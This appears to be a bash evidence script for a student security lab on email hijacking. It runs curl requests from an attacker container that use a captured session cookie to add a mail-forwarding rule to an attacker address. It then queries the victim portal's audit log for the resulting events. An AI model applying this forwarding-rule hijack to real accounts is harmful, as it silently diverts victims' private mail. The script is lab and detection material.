#!/bin/bash
source /tmp/ev_header.sh
clear
H 'DATN LAB — B3 EMAIL HIJACKING'
echo 'Run: EVID-20261202 | attacker 172.26.0.3'
echo
C 'curl -X POST /mail/forward; curl -X POST /mail/send'
docker exec -i web-attk-identity-session-hijacking.attacker.student bash -s <<'INNER'
BASE=http://172.26.0.2:8000
curl -s -o /dev/null -w 'forward rule: HTTP %{http_code}\n' -b /tmp/live.jar -c /tmp/live.jar -X POST "$BASE/mail/forward" --data-urlencode 'target=attacker@datn.local'
curl -s -o /dev/null -w 'send mail: HTTP %{http_code}\n' -b /tmp/live.jar -c /tmp/live.jar -X POST "$BASE/mail/send" --data-urlencode 'to=user01@datn.local' --data-urlencode 'subject=Forward test' --data-urlencode 'body=forwarded body'
INNER
echo
S '[AUDIT LOG]'
C 'jq select mailbox_rule_updated/mail_forwarded | tail -2'
docker exec web-attk-identity-session-hijacking.victim-portal.student jq -r 'select(.event_type=="mailbox_rule_updated" or .event_type=="mail_forwarded") | "\(.event_type) src=\(.src_ip) old=\(.old_rule // "-") new=\(.new_rule // .rule) jti=\(.jti)"' /var/log/datn/app.jsonl | tail -2
echo
echo 'Expected: rule update 303; mail 200; forwarded to attacker'
